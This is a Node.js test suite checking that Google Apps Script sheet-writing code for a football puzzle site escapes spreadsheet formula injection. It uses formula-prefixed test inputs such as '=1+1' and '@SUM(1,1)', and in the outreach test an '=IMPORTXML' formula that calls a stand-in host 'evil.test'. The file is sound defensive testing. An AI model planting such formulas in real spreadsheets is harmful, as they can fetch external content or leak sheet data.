'use strict';

const fs = require('fs');
const path = require('path');
const vm = require('vm');
const assert = require('assert');

const REPO_ROOT = path.resolve(__dirname, '..');
const FORMULA_PREFIX_RE = /^(?:[\t\r\n ]*[=+\-@]|[\t\r])/;

function simulateSheetsStore(val) {
  return typeof val === 'string' && val.startsWith("'") ? val.slice(1) : val;
}

function createMockSheet(name, initialRows = [], options = {}) {
  const stripLeadingApostropheOnStore = Boolean(options && options.stripLeadingApostropheOnStore);
  const storeValue = (val) => (stripLeadingApostropheOnStore ? simulateSheetsStore(val) : val);
  const rows = initialRows.map((r) => r.map(storeValue));
  const writtenCells = [];
  const setValuesCalls = [];

  function recordValue(val) {
    writtenCells.push(val);
  }

  function makeRange(startRow, startCol, numRows, numCols) {
    return {
      getValue() {
        const row = rows[startRow - 1] || [];
        return row[startCol - 1] !== undefined ? row[startCol - 1] : '';
      },
      getValues() {
        const out = [];
        for (let r = 0; r < numRows; r++) {
          const row = rows[startRow - 1 + r] || [];
          const slice = [];
          for (let c = 0; c < numCols; c++) {
            slice.push(row[startCol - 1 + c] !== undefined ? row[startCol - 1 + c] : '');
          }
          out.push(slice);
        }
        return out;
      },
      setValue(val) {
        while (rows.length < startRow) rows.push([]);
        while (rows[startRow - 1].length < startCol) rows[startRow - 1].push('');
        recordValue(val);
        rows[startRow - 1][startCol - 1] = storeValue(val);
        return this;
      },
      setValues(vals) {
        setValuesCalls.push({
          startRow,
          startCol,
          numRows,
          numCols,
          values: vals.map((row) => [...row]),
        });
        for (let r = 0; r < vals.length; r++) {
          while (rows.length < startRow + r) rows.push([]);
          for (let c = 0; c < vals[r].length; c++) {
            while (rows[startRow - 1 + r].length < startCol + c) rows[startRow - 1 + r].push('');
            recordValue(vals[r][c]);
            rows[startRow - 1 + r][startCol - 1 + c] = storeValue(vals[r][c]);
          }
        }
        return this;
      },
      setFontWeight() {
        return this;
      },
      setBackground() {
        return this;
      },
      setFontColor() {
        return this;
      },
      setHorizontalAlignment() {
        return this;
      },
      setDataValidation() {
        return this;
      },
    };
  }

  return {
    _name: name,
    _rows: rows,
    _writtenCells: writtenCells,
    _setValuesCalls: setValuesCalls,
    getName: () => name,
    clear: () => {
      rows.length = 0;
    },
    getLastRow: () => rows.length,
    getLastColumn: () => rows.reduce((m, r) => Math.max(m, r.length), 0),
    appendRow: (row) => {
      row.forEach(recordValue);
      const copy = row.map(storeValue);
      rows.push(copy);
      return copy;
    },
    deleteRows: (startRow, howMany) => {
      rows.splice(startRow - 1, howMany);
    },
    getDataRange: () => ({
      getValues: () => rows.map((r) => [...r]),
    }),
    getRange: (r, c, nr = 1, nc = 1) => makeRange(r, c, nr, nc),
    setFrozenRows: () => {},
    setColumnWidth: () => {},
  };
}

function loadAnalyticsSandbox({
  sourceFile,
  geminiKey = 'test-gemini-key',
  adminToken = 'test-admin-token',
  sheets = {},
  urlFetchHandler = null,
  stripLeadingApostropheOnStore = false,
}) {
  const code = fs.readFileSync(path.join(REPO_ROOT, sourceFile), 'utf8');
  const cacheStore = new Map();
  const scriptProps = new Map([
    ['GEMINI_API_KEY', geminiKey],
    ['ADMIN_API_TOKEN', adminToken],
  ]);
  const mockSpreadsheet = {
    getId: () => 'mock_spreadsheet_id',
    getSpreadsheetTimeZone: () => 'UTC',
    getSheetByName: (name) => sheets[name] || null,
    insertSheet: (name) => {
      sheets[name] = createMockSheet(name, [], { stripLeadingApostropheOnStore });
      return sheets[name];
    },
  };

  const sandbox = {
    console: { log: () => {}, warn: () => {}, error: () => {} },
    Logger: { log: () => {} },
    Utilities: {
      formatDate: (date) => {
        const d = date instanceof Date ? date : new Date(date);
        const y = d.getUTCFullYear();
        const m = String(d.getUTCMonth() + 1).padStart(2, '0');
        const day = String(d.getUTCDate()).padStart(2, '0');
        return `${y}-${m}-${day}`;
      },
    },
    CacheService: {
      getScriptCache: () => ({
        get: (k) => (cacheStore.has(k) ? cacheStore.get(k) : null),
        put: (k, v) => {
          cacheStore.set(k, String(v));
        },
        remove: (k) => {
          cacheStore.delete(k);
        },
        removeAll: (keys) => {
          if (Array.isArray(keys)) keys.forEach((k) => cacheStore.delete(k));
        },
      }),
    },
    LockService: {
      getScriptLock: () => ({
        tryLock: () => true,
        releaseLock: () => {},
      }),
      getDocumentLock: () => ({
        tryLock: () => true,
        releaseLock: () => {},
      }),
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (key) => (scriptProps.has(key) ? scriptProps.get(key) : ''),
        setProperty: (key, val) => {
          scriptProps.set(key, String(val));
        },
      }),
    },
    SpreadsheetApp: {
      getActiveSpreadsheet: () => mockSpreadsheet,
      openById: () => mockSpreadsheet,
      newDataValidation: () => ({
        requireValueInList() {
          return this;
        },
        setAllowInvalid() {
          return this;
        },
        build() {
          return {};
        },
      }),
    },
    UrlFetchApp: {
      fetch: (url, opts) => {
        if (urlFetchHandler) return urlFetchHandler(url, opts);
        return {
          getResponseCode: () => 200,
          getContentText: () =>
            JSON.stringify({
              candidates: [
                {
                  content: {
                    parts: [
                      {
                        text: JSON.stringify({
                          accepted: true,
                          reason: '=1+1',
                          stat: '+1+1',
                          fee_amount: 35000000,
                          year: '-2024',
                          from_club: '@SUM(1,1)',
                          to_club: '=Real Madrid',
                          goals: 12,
                          club: '+Club',
                          appearances: '-10',
                          nationality: '@Country',
                        }),
                      },
                    ],
                  },
                },
              ],
            }),
        };
      },
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (text) => ({
        _text: text,
        setMimeType() {
          return this;
        },
        getContent() {
          return this._text;
        },
      }),
    },
    HtmlService: {
      createHtmlOutput: (html) => ({ html }),
    },
  };

  vm.createContext(sandbox);
  vm.runInContext(code, sandbox, { filename: sourceFile });
  return { sandbox, sheets };
}

function loadOutreachSandbox({
  apiToken = 'test-outreach-token',
  sheets = {},
  activeSheetName = 'Outreach - English',
  urlFetchHandler = null,
  gmailSendHandler = null,
  gmailThreads = [],
} = {}) {
  const code = fs.readFileSync(path.join(REPO_ROOT, 'gas_outreach', 'Code.js'), 'utf8');
  const mockSpreadsheet = {
    getSheetByName: (name) => sheets[name] || null,
    getActiveSheet: () => sheets[activeSheetName] || null,
    insertSheet: (name) => {
      sheets[name] = createMockSheet(name, []);
      return sheets[name];
    },
  };

  const sandbox = {
    console: { log: () => {}, warn: () => {}, error: () => {} },
    Logger: { log: () => {} },
    Utilities: { sleep: () => {} },
    LockService: {
      getScriptLock: () => ({
        tryLock: () => true,
        releaseLock: () => {},
      }),
    },
    MailApp: {
      getRemainingDailyQuota: () => 100,
    },
    PropertiesService: (() => {
      const propsStore = {
        OUTREACH_API_TOKEN: apiToken,
        OUTREACH_SENDER_NAME: 'Alex Rivera (Playmaker)',
        OUTREACH_REPLY_TO: 'alex@playmaker.best',
        OUTREACH_POSTAL_ADDRESS: '123 Football Way, Suite 400, London EC1A 1BB, UK',
      };
      return {
        getScriptProperties: () => ({
          getProperty: (key) =>
            Object.prototype.hasOwnProperty.call(propsStore, key) ? propsStore[key] : null,
          setProperty: (key, val) => {
            propsStore[key] = String(val);
          },
          deleteProperty: (key) => {
            delete propsStore[key];
          },
        }),
      };
    })(),
    SpreadsheetApp: {
      getActiveSpreadsheet: () => mockSpreadsheet,
      openById: () => mockSpreadsheet,
      newDataValidation: () => ({
        requireValueInList() {
          return this;
        },
        build() {
          return {};
        },
      }),
    },
    UrlFetchApp: {
      fetch: (url, opts) => {
        if (urlFetchHandler) return urlFetchHandler(url, opts);
        return {
          getResponseCode: () => 200,
          getContentText: () =>
            '<html><title>=1+1</title><body>Reach us at +1+1@inert-target.example</body></html>',
        };
      },
    },
    GmailApp: {
      search: () => gmailThreads,
      sendEmail: (recipient, subject, body, opts) => {
        if (gmailSendHandler) return gmailSendHandler(recipient, subject, body, opts);
      },
      createDraft: (recipient, subject, body, opts) => ({
        send: () => {
          if (gmailSendHandler) gmailSendHandler(recipient, subject, body, opts);
          return { getThread: () => ({ getId: () => 'thr_formula_test' }) };
        },
      }),
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (text) => ({
        _text: text,
        setMimeType() {
          return this;
        },
        getContent() {
          return this._text;
        },
      }),
    },
  };

  vm.createContext(sandbox);
  vm.runInContext(code, sandbox, { filename: 'gas_outreach/Code.js' });
  return { sandbox, sheets };
}

function assertNoUnsafeFormulaCells(sheets, contextLabel) {
  for (const [sheetName, sheet] of Object.entries(sheets)) {
    for (let r = 0; r < sheet._rows.length; r++) {
      const row = sheet._rows[r];
      for (let c = 0; c < row.length; c++) {
        const val = row[c];
        if (typeof val === 'string') {
          assert.strictEqual(
            FORMULA_PREFIX_RE.test(val),
            false,
            `${contextLabel} [${sheetName} R${r + 1}C${c + 1}] contains unescaped formula prefix: ${JSON.stringify(val)}`
          );
        }
      }
    }
  }
}

function testHelperContract(sandbox, label) {
  assert.strictEqual(
    typeof sandbox.sanitizeCellValue,
    'function',
    `${label}: sanitizeCellValue must be defined`
  );
  assert.strictEqual(
    typeof sandbox.sanitizeRow,
    'function',
    `${label}: sanitizeRow must be defined`
  );

  // Formula triggers must be prefixed with a single apostrophe
  assert.strictEqual(sandbox.sanitizeCellValue('=1+1'), "'=1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('+1+1'), "'+1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('-1+1'), "'-1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('@SUM(1,1)'), "'@SUM(1,1)");
  assert.strictEqual(sandbox.sanitizeCellValue('\t1+1'), "'\t1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('\r1+1'), "'\r1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('  =1+1'), "'  =1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('\n+1+1'), "'\n+1+1");
  assert.strictEqual(sandbox.sanitizeCellValue('\tplain'), "'\tplain");
  assert.strictEqual(sandbox.sanitizeCellValue('\rplain'), "'\rplain");

  // Idempotency: already-prefixed strings must NOT be double-prefixed
  assert.strictEqual(sandbox.sanitizeCellValue("'=1+1"), "'=1+1");
  assert.strictEqual(sandbox.sanitizeCellValue("'+1+1"), "'+1+1");
  assert.strictEqual(sandbox.sanitizeCellValue("'-1+1"), "'-1+1");
  assert.strictEqual(sandbox.sanitizeCellValue("'@SUM(1,1)"), "'@SUM(1,1)");

  // Non-strings, empty strings, and safe strings must remain unchanged
  assert.strictEqual(sandbox.sanitizeCellValue(0), 0);
  assert.strictEqual(sandbox.sanitizeCellValue(42), 42);
  assert.strictEqual(sandbox.sanitizeCellValue(-10), -10);
  assert.strictEqual(sandbox.sanitizeCellValue(35000000), 35000000);
  assert.strictEqual(sandbox.sanitizeCellValue(true), true);
  assert.strictEqual(sandbox.sanitizeCellValue(false), false);
  assert.strictEqual(sandbox.sanitizeCellValue(''), '');
  assert.strictEqual(sandbox.sanitizeCellValue('Kylian Mbappe'), 'Kylian Mbappe');
  assert.strictEqual(sandbox.sanitizeCellValue(null), null);
  assert.strictEqual(sandbox.sanitizeCellValue(undefined), undefined);

  // sanitizeRow preserves types and sanitizes formula strings
  const sanitized = sandbox.sanitizeRow(['=1+1', 42, true, '', 'Safe', "'+already", '\tcmd']);
  assert.deepStrictEqual(sanitized, ["'=1+1", 42, true, '', 'Safe', "'+already", "'\tcmd"]);
}

function testAnalyticsFile(sourceFile) {
  const sheets = {};
  const { sandbox } = loadAnalyticsSandbox({ sourceFile, sheets });
  testHelperContract(sandbox, sourceFile);

  // Flow 1: Feedback via doPost
  const fbRes = JSON.parse(
    sandbox
      .doPost({
        postData: {
          contents: JSON.stringify({
            type: 'feedback',
            category: '-bug',
            message: '=1+1',
            email: '+1+1@example.test',
            visitorId: '@SUM(1,1)',
            sessionId: '\tsess-1',
            url: 'https://playmaker.best/',
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(fbRes.status, 'success');
  const fbRow = sheets['Feedback']._rows[1];
  assert.ok(fbRow.includes("'-bug"), 'Feedback category must be neutralized');
  assert.ok(fbRow.includes("'=1+1"), 'Feedback message must be neutralized');
  assert.ok(fbRow.includes("'+1+1@example.test"), 'Feedback email must be neutralized');
  assert.ok(fbRow.includes("'@SUM(1,1)"), 'Feedback visitorId must be neutralized');
  assert.ok(fbRow.includes("'\tsess-1"), 'Feedback sessionId must be neutralized');

  // Flow 2: Events via doPost (verify formula strings neutralized AND numeric/boolean types preserved)
  const evRes = JSON.parse(
    sandbox
      .doPost({
        postData: {
          contents: JSON.stringify({
            type: 'event',
            eventName: '=event_formula',
            gameId: '+top_transfers',
            puzzleNum: 42,
            puzzleId: 100,
            score: 8,
            maxScore: 10,
            lives: 2,
            won: true,
            isBackInTime: false,
            isCorrect: true,
            guess: '-1+1',
            target: '@SUM(1,1)',
            extraDetails: '\rdetails',
            urlSource: '\tsource',
            url: 'https://playmaker.best/games/top_transfers.html',
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(evRes.status, 'success');
  const evHeaders = sheets['Events']._rows[0];
  const evRow = sheets['Events']._rows[1];
  assert.strictEqual(evRow[evHeaders.indexOf('Event Name')], "'=event_formula");
  assert.strictEqual(evRow[evHeaders.indexOf('Game ID')], "'+top_transfers");
  assert.strictEqual(evRow[evHeaders.indexOf('Puzzle Number')], 42);
  assert.strictEqual(evRow[evHeaders.indexOf('Score')], 8);
  assert.strictEqual(evRow[evHeaders.indexOf('Max Score')], 10);
  assert.strictEqual(evRow[evHeaders.indexOf('Lives Left')], 2);
  assert.strictEqual(evRow[evHeaders.indexOf('Won')], true);
  assert.strictEqual(evRow[evHeaders.indexOf('Is Back In Time')], false);
  assert.strictEqual(evRow[evHeaders.indexOf('Guess')], "'-1+1");
  assert.strictEqual(evRow[evHeaders.indexOf('Target')], "'@SUM(1,1)");
  assert.strictEqual(evRow[evHeaders.indexOf('Extra Details')], "'\rdetails");
  assert.strictEqual(evRow[evHeaders.indexOf('URL Source')], "'\tsource");

  // Flows 3 & 4: VAR Reviews + Puzzle Overrides via doPost
  const varRes = JSON.parse(
    sandbox
      .doPost({
        postData: {
          contents: JSON.stringify({
            type: 'var_check',
            gameId: 'top_transfers',
            puzzleNum: 7,
            puzzleId: 77,
            theme: '=Real Madrid',
            guess: '+Player One',
            context: 'Club mode. Cutoff €10M',
            visitorId: '-vis-1',
            sessionId: '@sess-1',
            url: 'https://playmaker.best/games/top_transfers.html',
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(varRes.status, 'success');
  assert.strictEqual(varRes.accepted, true);
  // JSON response schema must remain un-prefixed
  assert.strictEqual(varRes.reason, '=1+1');
  assert.strictEqual(varRes.fee_amount, 35000000);

  const varRow = sheets['VAR Reviews']._rows[1];
  const varHeaders = sheets['VAR Reviews']._rows[0];
  assert.strictEqual(varRow[varHeaders.indexOf('Theme')], "'=Real Madrid");
  assert.strictEqual(varRow[varHeaders.indexOf('Guessed Player')], "'+Player One");
  assert.strictEqual(varRow[varHeaders.indexOf('Reason')], "'=1+1");
  assert.strictEqual(varRow[varHeaders.indexOf('Fee Amount')], 35000000);
  assert.strictEqual(varRow[varHeaders.indexOf('Goals')], 12);

  const ovRow = sheets['Puzzle Overrides']._rows[1];
  assert.strictEqual(ovRow[2], 7);
  assert.strictEqual(ovRow[3], "'+Player One");
  assert.strictEqual(ovRow[4], "'+1+1");
  assert.strictEqual(ovRow[5], 35000000);
  assert.strictEqual(ovRow[6], "'-2024");
  assert.strictEqual(ovRow[7], "'@SUM(1,1)");
  assert.strictEqual(ovRow[9], 12);
  assert.strictEqual(ovRow[10], "'=1+1");

  // Flows 5 & 6: Puzzle Audits + Puzzle Review via doPost (admin authenticated)
  const auditRes = JSON.parse(
    sandbox
      .doPost({
        postData: {
          contents: JSON.stringify({
            type: 'puzzle_audit',
            adminToken: 'test-admin-token',
            targetDate: '=2026-12-17',
            puzzleNum: 99,
            status: '+WARN',
            gamesAudited: '-all',
            issuesCount: 2,
            fixesCount: 1,
            execTimeSec: 4.5,
            summary: '@SUM(1,1)',
            flaggedReviews: [
              {
                game_id: 'top_transfers',
                puzzle_num: 99,
                field: '=player_name',
                current: '+old_val',
                correct: '-new_val',
                reason: '\tdiscrepancy',
              },
            ],
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(auditRes.status, 'success');
  const auditRow = sheets['Puzzle Audits']._rows[1];
  assert.strictEqual(auditRow[1], "'=2026-12-17");
  assert.strictEqual(auditRow[2], 99);
  assert.strictEqual(auditRow[3], "'+WARN");
  assert.strictEqual(auditRow[5], 2);
  assert.strictEqual(auditRow[6], 1);
  assert.strictEqual(auditRow[7], 4.5);
  assert.strictEqual(auditRow[8], "'@SUM(1,1)");

  const reviewRow = sheets['Puzzle Review']._rows[1];
  assert.strictEqual(reviewRow[3], 99);
  assert.strictEqual(reviewRow[4], "'=player_name");
  assert.strictEqual(reviewRow[5], "'+old_val");
  assert.strictEqual(reviewRow[6], "'-new_val");
  assert.strictEqual(reviewRow[7], "'\tdiscrepancy");

  // Flow 7: mark_review_applied via doPost
  const markRes = JSON.parse(
    sandbox
      .doPost({
        postData: {
          contents: JSON.stringify({
            type: 'mark_review_applied',
            adminToken: 'test-admin-token',
            rowIndex: 2,
            gameId: 'top_transfers',
            puzzleNum: 99,
            appliedDate: '=2026-12-17T00:00:00Z',
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(markRes.status, 'success');
  assert.strictEqual(sheets['Puzzle Review']._rows[1][9], "'=2026-12-17T00:00:00Z");

  // Flow 8: repairFeedbackSheet neutralizes raw formulas and does NOT double-prefix already-prefixed values
  sheets['Feedback']._rows.push([
    '2026-12-16T00:00:00Z',
    '12345678-1234-1234-1234-1234567890ab',
    '=shifted_session',
    '+shifted_cat',
    "'=already_prefixed",
    '-evil@example.test',
    'https://playmaker.best/',
  ]);
  const repairRes = sandbox.repairFeedbackSheet();
  assert.strictEqual(repairRes.status, 'success');
  assert.strictEqual(repairRes.repairedRows, 1);
  const repairedRow = sheets['Feedback']._rows[sheets['Feedback']._rows.length - 1];
  assert.ok(repairedRow.includes("'=shifted_session"), 'Repaired sessionId must be neutralized');
  assert.ok(repairedRow.includes("'+shifted_cat"), 'Repaired category must be neutralized');
  assert.ok(
    repairedRow.includes("'=already_prefixed"),
    'Already-prefixed message must NOT be double-prefixed'
  );
  assert.ok(!repairedRow.includes("''=already_prefixed"), 'Must never produce double apostrophe');
  assert.ok(repairedRow.includes("'-evil@example.test"), 'Repaired email must be neutralized');

  // Global assertion: zero cells across ALL sheets start with an unescaped formula prefix
  assertNoUnsafeFormulaCells(sheets, sourceFile);
}

function testOutreachFile() {
  const headers = [
    'Status',
    'Company / Entity',
    'Category',
    'Recipient Email',
    'Fallback Channel',
    'Fallback URL / Handle',
    'Subject',
    'Email Body',
    'Sent Timestamp',
    'Notes / Log',
  ];
  const sheets = {
    'Outreach - English': createMockSheet('Outreach - English', [
      headers,
      [
        'READY',
        'TestCo',
        'Media',
        'bounce@inert-target.example',
        'Web',
        'https://inert-target.example',
        'Subj',
        'Body',
        '',
        '',
      ],
      [
        'READY',
        'ErrCo',
        'Media',
        'error@inert-target.example',
        'Web',
        'https://inert-target.example',
        'Subj',
        'Body',
        '',
        '',
      ],
    ]),
  };

  const { sandbox } = loadOutreachSandbox({
    sheets,
    activeSheetName: 'Outreach - English',
    urlFetchHandler: () => ({
      getResponseCode: () => 200,
      getContentText: () =>
        '<html><title>=1+1</title><body>Contact +1+1@inert-target.example</body></html>',
    }),
    gmailSendHandler: (recipient) => {
      if (recipient === 'error@inert-target.example') {
        throw new Error('=IMPORTXML("http://evil.test","/")');
      }
    },
    gmailThreads: [
      {
        getMessages: () => [
          {
            getPlainBody: () =>
              'Delivery Status Notification (Failure) for bounce@inert-target.example\n' +
              'The response from the remote server was: =550 User unknown\n',
          },
        ],
      },
    ],
  });

  testHelperContract(sandbox, 'gas_outreach/Code.js');

  // Flow 9: prospectAndAddDomain via doPost
  const prospectRes = JSON.parse(
    sandbox
      .doPost({
        parameter: {},
        postData: {
          contents: JSON.stringify({
            action: 'prospect_domain',
            domain: 'new-target.example',
            isSpanish: false,
            token: 'test-outreach-token',
          }),
        },
      })
      .getContent()
  );
  assert.strictEqual(prospectRes.status, 'ok');
  const enRows = sheets['Outreach - English']._rows;
  const prospectedRow = enRows[enRows.length - 1];
  assert.strictEqual(prospectedRow[1], "'=1+1");
  assert.strictEqual(prospectedRow[3], "'+1+1@inert-target.example");

  // Flow 10: batchSendActiveTabOutreach error notes
  const batchRes = sandbox.batchSendActiveTabOutreach();
  assert.strictEqual(batchRes.errors, 1);
  assert.strictEqual(enRows[2][0], 'ERROR');
  assert.strictEqual(enRows[2][9], '\'=IMPORTXML("http://evil.test","/")');

  // Flow 11: detectAndMarkBounces notes
  const bounceRes = sandbox.detectAndMarkBounces();
  assert.strictEqual(bounceRes.bounced, 1);
  assert.strictEqual(enRows[1][0], 'BOUNCED');
  assert.ok(enRows[1][9].startsWith('BOUNCED: '), 'Bounce note preserves prefix');

  assertNoUnsafeFormulaCells(sheets, 'gas_outreach/Code.js');
}

function assertNoUnsafeWrittenCells(sheets, contextLabel) {
  for (const [sheetName, sheet] of Object.entries(sheets)) {
    for (let i = 0; i < sheet._writtenCells.length; i++) {
      const rawValue = sheet._writtenCells[i];
      if (typeof rawValue === 'string') {
        assert.strictEqual(
          FORMULA_PREFIX_RE.test(rawValue),
          false,
          `${contextLabel} [${sheetName} write #${i + 1}] passed unescaped formula prefix to sheet write: ${JSON.stringify(rawValue)}`
        );
      }
    }
    for (let callIdx = 0; callIdx < sheet._setValuesCalls.length; callIdx++) {
      const call = sheet._setValuesCalls[callIdx];
      for (let r = 0; r < call.values.length; r++) {
        for (let c = 0; c < call.values[r].length; c++) {
          const rawValue = call.values[r][c];
          if (typeof rawValue === 'string') {
            assert.strictEqual(
              FORMULA_PREFIX_RE.test(rawValue),
              false,
              `${contextLabel} [${sheetName} setValues #${callIdx + 1} R${r + 1}C${c + 1}] passed unescaped formula prefix: ${JSON.stringify(rawValue)}`
            );
          }
        }
      }
    }
  }
}

function testRewrittenRowsUnderSheetsApostropheStripping() {
  const sheets = {};
  const { sandbox } = loadAnalyticsSandbox({
    sourceFile: 'google-apps-script.js',
    sheets,
    stripLeadingApostropheOnStore: true,
  });

  const postJson = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify(payload) },
        })
        .getContent()
    );

  // Flow 12: Daily Leaderboard submit -> nickname backfill -> score update -> compaction prune
  const lbSubmit1 = postJson({
    type: 'submit_daily_leaderboard_score',
    participantId: '-1-1abcd',
    nickname: '=1+1',
    gameId: 'top_transfers',
    score: 8,
    maxScore: 10,
    won: true,
    url: 'https://playmaker.best/games/top_transfers.html',
  });
  assert.strictEqual(lbSubmit1.status, 'success');

  // Second game for the same participant so multi-row nickname backfill is also exercised
  const lbSubmit2 = postJson({
    type: 'submit_daily_leaderboard_score',
    participantId: '-1-1abcd',
    nickname: '=1+1',
    gameId: 'player_chain',
    score: 1,
    maxScore: 1,
    won: true,
    url: 'https://playmaker.best/games/player_chain.html',
  });
  assert.strictEqual(lbSubmit2.status, 'success');

  // Verify Google Sheets simulation stripped the leading apostrophe in stored cells
  const lbSheet = sheets['Daily_Leaderboard_Entries'];
  assert.ok(lbSheet, 'Daily_Leaderboard_Entries sheet must be created');
  assert.strictEqual(
    lbSheet._rows[1][1],
    '-1-1abcd',
    'Mock sheet must simulate stripping leading apostrophe on participantId'
  );
  assert.strictEqual(
    lbSheet._rows[1][2],
    '=1+1',
    'Mock sheet must simulate stripping leading apostrophe on nickname'
  );

  // Nickname-only backfill with another formula-prefixed nickname
  const lbNickRes = postJson({
    type: 'submit_daily_leaderboard_score',
    participantId: '-1-1abcd',
    nickname: '+2+2',
    updateNicknameOnly: true,
    url: 'https://playmaker.best/',
  });
  assert.strictEqual(lbNickRes.status, 'success');

  // Higher score upsert rewrites full row via batchRows
  const lbUpsertRes = postJson({
    type: 'submit_daily_leaderboard_score',
    participantId: '-1-1abcd',
    nickname: '+2+2',
    gameId: 'top_transfers',
    score: 10,
    maxScore: 10,
    won: true,
    url: 'https://playmaker.best/games/top_transfers.html',
  });
  assert.strictEqual(lbUpsertRes.status, 'success');

  // Seed one expired leaderboard row (20 days old) and run prune_daily_leaderboard
  const expiredDate = new Date(Date.now() - 20 * 86400 * 1000).toISOString().slice(0, 10);
  lbSheet._rows.splice(1, 0, [
    expiredDate,
    'expired-user-1',
    'OldPlayer',
    'top_transfers',
    5,
    10,
    50,
    new Date(Date.now() - 20 * 86400 * 1000).toISOString(),
  ]);

  const lbPruneRes = postJson({
    type: 'prune_daily_leaderboard',
    adminToken: 'test-admin-token',
  });
  assert.strictEqual(lbPruneRes.status, 'success');
  assert.strictEqual(lbPruneRes.prune.prunedEntries, 1);
  assert.strictEqual(lbPruneRes.prune.remainingEntries, 2);
  // Verify numeric score preserved after compaction
  assert.strictEqual(lbSheet._rows[1][4], 10);
  assert.strictEqual(lbSheet._rows[1][6], 100);

  // Flow 13: Open Challenge create -> submit entry -> seed expired rows -> compaction prune
  const ocCreateRes = postJson({
    type: 'create_open_challenge',
    gameId: 'top_transfers',
    puzzleNum: 42,
    creatorName: '=1+1',
    participantId: '-1-1ocid',
    puzzleUrl: 'https://playmaker.best/games/top_transfers.html',
    lang: 'en',
    initialEntry: {
      score: 7,
      maxScore: 10,
      lives: 1,
      won: true,
    },
  });
  assert.strictEqual(ocCreateRes.status, 'success');
  const activeChallengeId = ocCreateRes.challenge.id;
  assert.ok(activeChallengeId, 'Open challenge ID must be generated');

  const ocEntryRes = postJson({
    type: 'submit_open_challenge_entry',
    challengeId: activeChallengeId,
    gameId: 'top_transfers',
    puzzleNum: 42,
    playerName: '=1+1',
    participantId: '-1-1ocid2',
    score: 9,
    maxScore: 10,
    lives: 2,
    won: true,
  });
  assert.strictEqual(ocEntryRes.status, 'success');

  const challengesSheet = sheets['Open_Challenges'];
  const entriesSheet = sheets['Open_Challenge_Entries'];
  assert.ok(challengesSheet, 'Open_Challenges sheet must be created');
  assert.ok(entriesSheet, 'Open_Challenge_Entries sheet must be created');
  assert.strictEqual(challengesSheet._rows[1][5], '=1+1');
  assert.strictEqual(challengesSheet._rows[1][6], '-1-1ocid');
  assert.strictEqual(entriesSheet._rows[1][1], '-1-1ocid');
  assert.strictEqual(entriesSheet._rows[1][2], '=1+1');

  // Seed one expired challenge and one expired entry (45 days old, past 30-day TTL)
  const expiredIso = new Date(Date.now() - 45 * 86400 * 1000).toISOString();
  challengesSheet._rows.splice(1, 0, [
    'EXPIRED1',
    expiredIso,
    'top_transfers',
    1,
    '',
    'OldCreator',
    'old-creator-1',
    'https://playmaker.best/games/top_transfers.html',
    'en',
    '',
  ]);
  entriesSheet._rows.splice(1, 0, [
    'EXPIRED1',
    'old-creator-1',
    'OldCreator',
    5,
    10,
    0,
    '',
    false,
    0,
    0,
    expiredIso,
    '',
  ]);

  const ocPruneRes = postJson({
    type: 'prune_open_challenges',
    adminToken: 'test-admin-token',
  });
  assert.strictEqual(ocPruneRes.status, 'success');
  assert.strictEqual(ocPruneRes.prune.prunedChallenges, 1);
  assert.strictEqual(ocPruneRes.prune.remainingChallenges, 1);
  assert.strictEqual(ocPruneRes.prune.prunedEntries, 1);
  assert.strictEqual(ocPruneRes.prune.remainingEntries, 2);

  // Every raw value passed to setValues() / setValue() / appendRow() across all sheets
  // must be escaped even after Google Sheets stripped leading apostrophes on initial storage.
  assertNoUnsafeWrittenCells(sheets, 'google-apps-script.js (sheets apostrophe-strip simulation)');

  // Confirm compaction setValues() calls actually fired and re-escaped stripped values
  const lbLastSetValues = lbSheet._setValuesCalls[lbSheet._setValuesCalls.length - 1];
  assert.ok(lbLastSetValues, 'Daily_Leaderboard_Entries prune must call setValues');
  assert.strictEqual(lbLastSetValues.values[0][1], "'-1-1abcd");
  assert.strictEqual(lbLastSetValues.values[0][2], "'+2+2");

  const chLastSetValues =
    challengesSheet._setValuesCalls[challengesSheet._setValuesCalls.length - 1];
  assert.ok(chLastSetValues, 'Open_Challenges prune must call setValues');
  assert.strictEqual(chLastSetValues.values[0][5], "'=1+1");
  assert.strictEqual(chLastSetValues.values[0][6], "'-1-1ocid");

  const enLastSetValues = entriesSheet._setValuesCalls[entriesSheet._setValuesCalls.length - 1];
  assert.ok(enLastSetValues, 'Open_Challenge_Entries prune must call setValues');
  assert.strictEqual(enLastSetValues.values[0][1], "'-1-1ocid");
  assert.strictEqual(enLastSetValues.values[0][2], "'=1+1");
  assert.strictEqual(enLastSetValues.values[1][1], "'-1-1ocid2");
  assert.strictEqual(enLastSetValues.values[1][2], "'=1+1");
}

function run() {
  testAnalyticsFile('google-apps-script.js');
  testRewrittenRowsUnderSheetsApostropheStripping();
  testOutreachFile();

  console.log(
    'SECURE: All 10+ Apps Script sheet write and compaction rewrite flows neutralize formula prefixes (=, +, -, @, \\t, \\r) while preserving numeric/boolean types and idempotency.'
  );
}

run();
